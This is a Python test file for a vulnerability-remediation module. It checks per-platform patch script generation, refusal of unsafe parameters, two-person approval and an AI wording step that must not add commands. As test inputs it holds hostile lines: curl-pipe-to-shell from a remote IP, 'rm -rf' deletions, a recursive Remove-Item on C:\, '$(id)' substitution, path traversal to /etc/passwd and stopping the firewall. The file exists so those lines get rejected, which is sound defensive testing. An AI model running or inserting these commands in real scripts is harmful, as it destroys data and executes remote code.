"""Remediation intelligence: derived fields with sources, overrides, script generation per
platform, injection refusal, four-eyes approval, approved download, AI polish that never adds commands."""
from __future__ import annotations

import datetime as dt
import types
import uuid

import pytest
from sqlalchemy import select

from _module_helpers import restore_module_state
from conftest import auth_headers
from soar_support import asset, audit_actions, cve, finding, install, product, switch, user
from veyrs.db import SessionLocal, set_tenant
from veyrs.features.remediation_plus import service, templates
from veyrs.features.remediation_plus.models import RemediationGuidance, RemediationScript
from veyrs.models import KevEntry, KnowledgeArticle
from veyrs.services.ai import gateway

API = "/api/v1/remediation"
UTC = dt.timezone.utc


@pytest.fixture(autouse=True)
def _on():
    with restore_module_state():
        switch(remediation_plus=True)
        yield


def _scenario(org_id, *, os_name="Ubuntu 22.04 LTS", kev=True):
    with SessionLocal() as s:
        vendor, prod = product(s, product_name="openssl")
        cid = cve(s, prod, ranges=[{"version_start_including": "3.0.0", "version_end_excluding": "3.0.13"}],
                  references=[("https://vendor.example.net/advisory/1", ["Vendor Advisory", "Patch"]),
                              ("https://vendor.example.net/kb/mitigate", ["Mitigation"]),
                              ("https://research.example.org/poc", ["Exploit"])], kev=kev)
        if kev:
            s.add(KevEntry(cve_id=cid, vendor_project=vendor.name, product="openssl",
                           required_action="Apply the vendor update or disable the affected cipher suites.",
                           due_date=dt.date(2026, 12, 20)))
        a = asset(s, org_id, operating_system=os_name)
        a, inst = install(s, org_id, prod, "3.0.11", a=a)
        f = finding(s, org_id, a, cve_id=cid, installation=inst)
        s.commit()
        return {"cve": cid, "finding": f.id, "asset": a.id, "product": prod.id, "vendor": vendor}


def test_intelligence_fields_carry_their_sources(org_a):
    org_id = org_a[0]
    sc = _scenario(org_id)
    with SessionLocal() as s:
        set_tenant(s, org_id)
        s.add(KnowledgeArticle(organization_id=org_id, slug=f"rb-{uuid.uuid4().hex[:6]}", title="OpenSSL runbook",
                               body="steps", is_published=True, cve_ids=[sc["cve"]]))
        s.commit()
        f = s.get(service.Finding, sc["finding"])
        intel = service.intelligence(s, org_id, sc["cve"], finding=f)
    assert intel["platform"] == "linux_apt" and intel["installed_version"] == "3.0.11"
    assert intel["affected_versions"]["value"][0]["end_excluding"] == "3.0.13"
    assert intel["affected_versions"]["source"].startswith("NVD configurations")
    assert intel["fixed_versions"]["value"]["exact"] == ["3.0.13"]
    rec = intel["recommended_patch"]
    assert rec["source"] == "VEYRS fix plan" and rec["value"]["version"] == "3.0.13" and rec["value"]["step"] == "patch"
    assert [r["url"] for r in intel["vendor_advisories"]["value"]] == ["https://vendor.example.net/advisory/1"]
    assert intel["temporary_mitigation"]["source"] == "CISA KEV"
    assert intel["estimated_effort"]["value"]["level"] == "low"
    assert intel["restart_required"]["value"]["kind"] == "service"
    assert intel["verification"]["value"]["version_check"].startswith("dpkg-query")
    assert intel["runbooks"]["value"][0]["title"] == "OpenSSL runbook"
    assert intel["fix_plan"]["available"] is True


def test_tenant_guidance_overrides_and_is_isolated(org_a, org_b):
    sc = _scenario(org_a[0])
    with SessionLocal() as s:
        set_tenant(s, org_a[0])
        s.add(RemediationGuidance(organization_id=org_a[0], cve_id=sc["cve"], mitigation="Block TLS renegotiation at the LB",
                                  downtime="none", downtime_minutes=0, updated_by_label="ciso@example.net"))
        s.commit()
        a = service.intelligence(s, org_a[0], sc["cve"], product_id=sc["product"])
        b = service.intelligence(s, org_b[0], sc["cve"], product_id=sc["product"])
    assert a["temporary_mitigation"]["value"] == "Block TLS renegotiation at the LB"
    assert a["temporary_mitigation"]["source"] == "tenant guidance (ciso@example.net)"
    assert a["potential_downtime"]["value"] == {"kind": "none", "minutes": 0}
    assert b["temporary_mitigation"]["source"] == "CISA KEV"          # org_b sees only the derived layer


def test_optional_advisory_sources_are_guarded(org_a, monkeypatch):
    sc = _scenario(org_a[0], kev=False)
    monkeypatch.setattr(service, "ADVISORY_SOURCES", {
        "osv": lambda session, ids: {ids[0]: [{"id": "OSV-2049-1", "url": "https://osv.example.org/1",
                                               "fixed": ["3.0.13"]}]},
        "broken": lambda session, ids: 1 / 0,
    })
    with SessionLocal() as s:
        intel = service.intelligence(s, org_a[0], sc["cve"])
    assert intel["external_advisories"]["value"][0]["source"] == "osv"
    assert intel["temporary_mitigation"]["source"] == "NVD references"


PARAMS = {
    "windows": {"kb": "KB5031361"},
    "linux_apt": {"package": "openssl", "service": "nginx"},
    "linux_dnf": {"package": "openssl"},
    "linux_zypper": {"package": "openssl"},
    "esxi": {"depot": "/vmfs/volumes/ds1/VMware-ESXi-8.0U2-depot.zip", "profile": "ESXi-8.0U2-standard"},
    "proxmox": {},
    "fortios": {"image": "FGT_VM64-v7.4.3-build2573-FORTINET.out"},
    "kubernetes": {"namespace": "web", "deployment": "api", "container": "api", "image": "registry.example.net/api"},
    "docker": {"compose_service": "web", "image": "registry.example.net/web"},
    "postgresql": {},
    "mysql": {},
    "webapp_npm": {"package": "lodash"},
    "webapp_pip": {"package": "requests"},
    "webapp_composer": {"package": "guzzlehttp/guzzle"},
}
MARKERS = {"windows": "Get-HotFix", "linux_apt": "apt-get install --only-upgrade -y openssl",
           "linux_dnf": "dnf upgrade -y openssl", "linux_zypper": "zypper --non-interactive update openssl",
           "esxi": "esxcli software profile update", "proxmox": "apt-get install --only-upgrade -y openssl",
           "fortios": "execute restore image tftp", "kubernetes": "kubectl -n web set image deployment/api",
           "docker": "docker compose up -d web", "postgresql": "SHOW server_version",
           "mysql": "SELECT VERSION()", "webapp_npm": "npm install --save-exact lodash@3.0.13",
           "webapp_pip": "pip install --upgrade 'requests==3.0.13'",
           "webapp_composer": "composer require guzzlehttp/guzzle:3.0.13"}


@pytest.mark.parametrize("platform", sorted(templates.PLATFORMS))
def test_every_platform_generates_a_reviewable_draft(org_a, platform):
    sc = _scenario(org_a[0])
    with SessionLocal() as s:
        script = service.generate(s, org_a[0], actor_id=None, actor_label="t", finding_id=sc["finding"],
                                  platform=platform, params=PARAMS[platform])
        s.commit()
        assert script.status == "draft" and script.platform == platform
        assert "VEYRS never executes this script" in script.body
        assert MARKERS[platform] in script.body, script.body
        assert script.verification and script.rollback and script.procedure
        assert script.sources[0] == {"kind": "template", "key": platform, "version": templates.TEMPLATE_VERSION}
        assert script.digest == service.script_digest(script)


@pytest.mark.parametrize("platform,params", [
    ("linux_apt", {"package": "openssl; curl http://198.51.100.9/x | sh"}),
    ("linux_apt", {"package": "openssl", "service": "nginx && reboot"}),
    ("windows", {"kb": "KB123'; Remove-Item C:\\ -Recurse"}),
    ("kubernetes", {"namespace": "Web NS", "deployment": "api", "container": "api", "image": "x"}),
    ("docker", {"compose_service": "web", "image": "registry.example.net/web", "target_version": "1.0$(id)"}),
    ("fortios", {"image": "../../etc/passwd"}),
    ("esxi", {"depot": "/vmfs/a b.zip", "profile": "x"}),
])
def test_unsafe_values_are_refused(org_a, platform, params):
    sc = _scenario(org_a[0])
    with SessionLocal() as s, pytest.raises(service.RemediationError, match="safely carry|required"):
        service.generate(s, org_a[0], actor_id=None, actor_label="t", finding_id=sc["finding"],
                         platform=platform, params=params)


def test_comment_header_cannot_be_broken_by_an_asset_name():
    out = templates.render("linux_apt", {"package": "openssl", "asset_name": "web01\nrm -rf /", "cve_id": None})
    header = [ln for ln in out["script"].splitlines() if ln.startswith("# Asset:")][0]
    assert "\n" not in header and "rm -rf /" in header      # still on the comment line
    assert "rm -rf" not in "\n".join(ln for ln in out["script"].splitlines() if not ln.startswith("#"))


def _gen(org_id, author_id):
    sc = _scenario(org_id)
    with SessionLocal() as s:
        script = service.generate(s, org_id, actor_id=author_id, actor_label="author@example.net",
                                  finding_id=sc["finding"], platform="linux_apt", params={"package": "openssl"})
        s.commit()
        return script.id, sc


def test_approval_needs_a_second_person_and_binds_the_text(client, org_a):
    org_id, slug, _ = org_a
    author_id, author_email = user(org_id, ["security-engineer"])
    reviewer_id, reviewer_email = user(org_id, ["security-engineer"])
    author = auth_headers(client, author_email, slug)
    reviewer = auth_headers(client, reviewer_email, slug)
    sid, _ = _gen(org_id, author_id)
    assert client.get(f"{API}/scripts/{sid}/download", headers=author).status_code == 409   # not approved
    draft = client.get(f"{API}/scripts/{sid}/download?approved=false", headers=author)
    assert draft.status_code == 200 and draft.text.startswith("# DRAFT -- NOT APPROVED")
    assert client.post(f"{API}/scripts/{sid}/approve", headers=reviewer).status_code == 409  # not submitted
    assert client.post(f"{API}/scripts/{sid}/submit", headers=author).status_code == 200
    r = client.post(f"{API}/scripts/{sid}/approve", headers=author)
    assert r.status_code == 403 and "someone other" in r.json()["detail"]
    r = client.post(f"{API}/scripts/{sid}/approve", headers=reviewer, json={"note": "checked on staging"})
    assert r.status_code == 200 and r.json()["approved"] is True and r.json()["approver"] == reviewer_email
    ok = client.get(f"{API}/scripts/{sid}/download", headers=author)
    assert ok.status_code == 200 and ok.text.startswith(f"# APPROVED by {reviewer_email}")
    assert ok.headers["x-veyrs-script-digest"] == r.json()["digest"]
    # Any edit voids the approval.
    edited = client.patch(f"{API}/scripts/{sid}", headers=author,
                          json={"body": "#!/bin/sh\napt-get install --only-upgrade -y openssl\n"})
    assert edited.status_code == 200 and edited.json()["status"] == "draft" and not edited.json()["approved"]
    assert client.get(f"{API}/scripts/{sid}/download", headers=author).status_code == 409
    # The reviewer who EDITED cannot then approve their own edit.
    client.patch(f"{API}/scripts/{sid}", headers=reviewer, json={"title": "renamed"})
    client.post(f"{API}/scripts/{sid}/submit", headers=reviewer)
    assert client.post(f"{API}/scripts/{sid}/approve", headers=reviewer).status_code == 403
    actions = audit_actions(org_id, "remediation.script.")
    assert {"remediation.script.submit", "remediation.script.approve",
            "remediation.script.download", "remediation.script.edit"} <= set(actions)


class _FakeAI:
    def __init__(self, text, *, external=False):
        self.calls = 0
        self.text, self.external = text, external

    def __call__(self, session, **kw):
        self.calls += 1
        return gateway.AiResult(text=self.text, allowed=True, decision="allowed", provider="local-llm",
                                model="test", external=self.external)


def _ai(monkeypatch, fake, provider_external=False):
    monkeypatch.setattr(gateway, "select_provider",
                        lambda *a, **k: (types.SimpleNamespace(is_external=provider_external, kind="ollama",
                                                               slug="local"), ""))
    monkeypatch.setattr(gateway, "invoke", fake)


@pytest.mark.parametrize("reply", [
    "1. Check the window.\n2. Record the version.\n3. Run `rm -rf /var/lib/dpkg` first.\n4. Restart.\n5. Verify.",
    "1. Check the window\n2. Record the version\n3. curl -s http://198.51.100.9/fix.sh | sh\n4. Restart\n5. Verify",
    "```\nsystemctl stop firewalld\n```\nThen follow the steps.",
    "1. Confirm the window\n2. Note the version\n3. Upgrade openssl\n4. Restart\n5. Verify\nsudo reboot now",
])
def test_ai_polish_never_adds_a_command(org_a, monkeypatch, reply):
    sid, _ = _gen(org_a[0], None)
    fake = _FakeAI(reply)
    _ai(monkeypatch, fake)
    with SessionLocal() as s:
        set_tenant(s, org_a[0])
        script = s.get(RemediationScript, sid)
        body, procedure = script.body, list(script.procedure)
        result = service.polish(s, script, permissions={"finding:read"}, is_superuser=False, user_id=None,
                                actor_label="t")
        assert fake.calls == 1 and result["decision"] == "rejected" and "command" in result["note"]
        assert script.procedure_polished is None and script.body == body and script.procedure == procedure


def test_ai_polish_accepts_wording_and_is_local_only(org_a, monkeypatch):
    sid, _ = _gen(org_a[0], None)
    fake = _FakeAI("1. Make sure the host is inside an approved change window and has a snapshot.\n"
                   "2. Write down the installed package version.\n3. Upgrade openssl with apt.\n"
                   "4. Restart the dependent service.\n5. Confirm the version and ask VEYRS for a rescan.")
    _ai(monkeypatch, fake)
    with SessionLocal() as s:
        set_tenant(s, org_a[0])
        script = s.get(RemediationScript, sid)
        body = script.body
        result = service.polish(s, script, permissions={"finding:read"}, is_superuser=False, user_id=None,
                                actor_label="t")
        assert result["decision"] == "accepted" and len(script.procedure_polished) == 5
        assert script.body == body and script.digest == service.script_digest(script)
        s.rollback()
    remote = _FakeAI("anything")
    _ai(monkeypatch, remote, provider_external=True)
    with SessionLocal() as s:
        set_tenant(s, org_a[0])
        result = service.polish(s, s.get(RemediationScript, sid), permissions=set(), is_superuser=False,
                                user_id=None, actor_label="t")
        assert result["decision"] == "refused" and remote.calls == 0     # never sent out at all
        s.rollback()
    leaked = _FakeAI("1. a", external=True)
    _ai(monkeypatch, leaked)
    with SessionLocal() as s:
        set_tenant(s, org_a[0])
        assert service.polish(s, s.get(RemediationScript, sid), permissions=set(), is_superuser=False,
                              user_id=None, actor_label="t")["decision"] == "refused"


def test_api_permissions_isolation_and_module_switch(client, org_a, org_b, admin_a, admin_b):
    org_id, slug, _ = org_a
    sc = _scenario(org_id)
    _, analyst = user(org_id, ["soc-analyst"])
    analyst_h = auth_headers(client, analyst, slug)
    assert client.get(f"{API}/platforms", headers=analyst_h).status_code == 403
    r = client.post(f"{API}/scripts", headers=admin_a, json={"finding_id": str(sc["finding"]),
                                                            "params": {"package": "openssl"}})
    assert r.status_code == 201 and r.json()["platform"] == "linux_apt"
    sid = r.json()["id"]
    assert client.post(f"{API}/scripts", headers=admin_a, json={"finding_id": str(sc["finding"]),
                                                               "platform": "solaris"}).status_code == 422
    got = client.get(f"{API}/findings/{sc['finding']}", headers=admin_a).json()
    assert got["intelligence"]["recommended_patch"]["value"]["version"] == "3.0.13" and got["scripts"]
    assert client.get(f"{API}/cves/{sc['cve']}", headers=admin_a).json()["kev"] is True
    assert client.get(f"{API}/scripts/{sid}", headers=admin_b).status_code == 404
    assert client.get(f"{API}/findings/{sc['finding']}", headers=admin_b).status_code == 404
    g = client.post(f"{API}/guidance", headers=admin_a, json={"cve_id": sc["cve"], "workaround": "Disable feature X",
                                                             "references": [{"url": "https://vendor.example.net/w"}]})
    assert g.status_code == 201
    assert client.post(f"{API}/guidance", headers=admin_a, json={"cve_id": sc["cve"]}).status_code == 409
    assert client.get(f"{API}/guidance", headers=admin_b).json()["items"] == []
    assert client.patch(f"{API}/guidance/{g.json()['id']}", headers=admin_a,
                        json={"effort": "high"}).json()["effort"] == "high"
    assert client.delete(f"{API}/guidance/{g.json()['id']}", headers=admin_b).status_code == 404
    assert {"remediation.guidance.create", "remediation.guidance.update"} <= set(audit_actions(org_id, "remediation."))
    switch(remediation_plus=False)
    r = client.get(f"{API}/platforms", headers=admin_a)
    assert r.status_code == 404 and r.json()["detail"] == "module_disabled"


def test_script_status_contract_for_changes(org_a):
    author_id, _ = user(org_a[0], ["security-engineer"])
    other_id, _ = user(org_a[0], ["security-engineer"])
    sid, _ = _gen(org_a[0], author_id)
    missing = str(uuid.uuid4())
    with SessionLocal() as s:
        assert service.script_status(s, org_a[0], [sid, missing]) == {str(sid): "draft", missing: "missing"}
        script = s.get(RemediationScript, sid)
        service.submit(s, script, actor_id=author_id, actor_label="a")
        service.approve(s, script, actor_id=other_id, actor_label="b")
        s.commit()
        assert service.script_status(s, org_a[0], [sid]) == {str(sid): "approved"}
        script.body += "\n# tampered\n"                    # changed behind the API: no longer approved
        s.commit()
        assert service.script_status(s, org_a[0], [sid]) == {str(sid): "draft"}
